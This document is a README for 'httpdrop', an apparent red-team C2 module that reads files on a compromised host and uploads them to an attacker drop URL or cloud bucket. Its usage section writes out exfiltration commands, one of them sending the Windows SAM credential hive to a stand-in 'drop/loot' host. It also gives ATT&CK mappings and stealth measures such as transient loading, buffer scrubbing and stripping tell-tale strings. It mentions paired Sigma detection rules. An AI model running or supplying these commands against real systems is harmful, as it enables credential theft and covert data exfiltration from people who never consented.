# httpdrop — cross-platform HTTP(S) exfil BOF

Reads a file **on the target** and PUTs its bytes to an HTTP(S) drop URL. It is the
lowest-footprint tier of the exfil capability: the logic never lives in the static
rascal binary — it is loaded transiently as a signed BOF, runs, and its plaintext
buffer is scrubbed before return (P4).

It mirrors the wire behaviour of the pure-Go **`exfil`** peer command:

| Wire element | Value |
|--------------|-------|
| Method | `PUT` |
| `Content-Type` | `application/octet-stream` |
| `X-Egress-Auth` | the drop secret (gate header; matches the egress `drop-sink`) |
| `X-Drop-Name` | suggested object name (defaults to the file's basename) |

The drop URL can be **anything that accepts a PUT**: a presigned S3/GCS/Azure bucket
URL (zero infrastructure) or an egress `drop-sink` (`egress deploy --backend drop-sink`).

ATT&CK: **T1041** (Exfiltration Over C2 — when pointed at a drop-sink) / **T1567.002**
(Exfil to Cloud Storage — when pointed at a bucket URL).

## Usage

Delivered through the normal armory workflow (signed `RDBOFSIG1` envelope,
transfer-once AES-GCM cache, `--require-signed-bofs` verified before exec):

```
kitgen armory add httpdrop --file httpdrop.coff.x64.o   --os windows --arch x64  [--sign <priv-b64>]
kitgen armory add httpdrop --file httpdrop.elf.x64.o    --os linux   --arch x64
kitgen armory add httpdrop --file httpdrop.elf.arm64.o  --os linux   --arch arm64
kitgen armory add httpdrop --file httpdrop.macho.arm64.o --os darwin  --arch arm64
```

Run it (args packed via the controller's `--` typed-arg packer; four `z:` strings):

```
armory exec httpdrop -- z:https://bucket.example/loot.bin z:<secret> z:<drop-name> z:C:\path\to\file
# or ad-hoc:
bof httpdrop.coff.x64.o -- z:https://drop/loot z: z:sam z:C:\Windows\System32\config\SAM
```

Argument order: **URL, secret, drop-name, target-file** (secret / drop-name may be
empty strings). No wire or cache changes — it rides the existing `bof` / `armory exec`
path.

## Honesty matrix

| Platform | Format | TLS | Status |
|----------|--------|-----|--------|
| Windows x64 | COFF | WinHTTP (OS, no linked crypto) | **Full.** Streams the body with `WinHttpWriteData`; verifies via WinHttp status code. |
| Linux x64/arm64 | ELF | `dlopen` libssl (OpenSSL) | **Feasible; requires a cgo rascal build** (`bof.LoaderActive`). Static `CGO_ENABLED=0` rascals have no object loader — use the `exfil` command. |
| macOS arm64 | Mach-O | `dlopen` libssl (LibreSSL `/usr/lib/libssl.dylib`) | **Best-effort.** `loader_darwin.go` is arm64-only and JIT-gated (needs the JIT entitlement); never detonated on the bench. JIT-hardened processes cannot load it — use the `exfil` command. |
| macOS x86_64 | — | — | **Not supported** → use the `exfil` command. |
| any static `CGO=0` | — | — | **No object loader** → use the `exfil` command. |

## Rest-gaps (honesty contract)

- **No PSK seal.** The BOF uploads the file **raw** (cleartext at rest on the drop,
  modulo TLS in transit). For a body sealed with the engagement PSK (ciphertext at
  rest), use the pure-Go `exfil` command (`--seal`, on by default). The BOF's success
  line says `RAW/unsealed` so this is never silent.
- **One-shot PUT.** No chunking/resume across requests; the whole file is read into
  memory (bounded by target RAM) and streamed in one request. Very large files or
  slow links may exceed a serverless drop's request/timeout limits.
- **TLS trust.** The POSIX path does not pin or verify the server certificate (the
  default `SSL_CTX` verify mode is permissive here) — it is an exfil PUT, not a
  mutually-authenticated channel. Windows WinHTTP uses the OS trust store.
- **libssl presence.** The POSIX TLS path needs a loadable `libssl` on the target;
  if absent it fails honestly (`libssl unavailable`), it does not fall back to
  cleartext. Use an `http://` URL only if you deliberately want plaintext.
- Paired detection: `detection/sigma/httpdrop_exfil_windows.yml`,
  `detection/sigma/httpdrop_exfil_linux.yml`.

## Build

```
./build.sh   # needs zig on PATH; emits the 4 objects above
```

Symbol hygiene is enforced: `strings *.o | grep -i raccoon` must be empty; the COFF
must not reference `__chkstk_ms`/`memcpy`/`memset` (the loader cannot resolve them —
`build.sh` passes `-mno-stack-arg-probe` and `bofdefs.h` supplies freestanding mem
helpers).
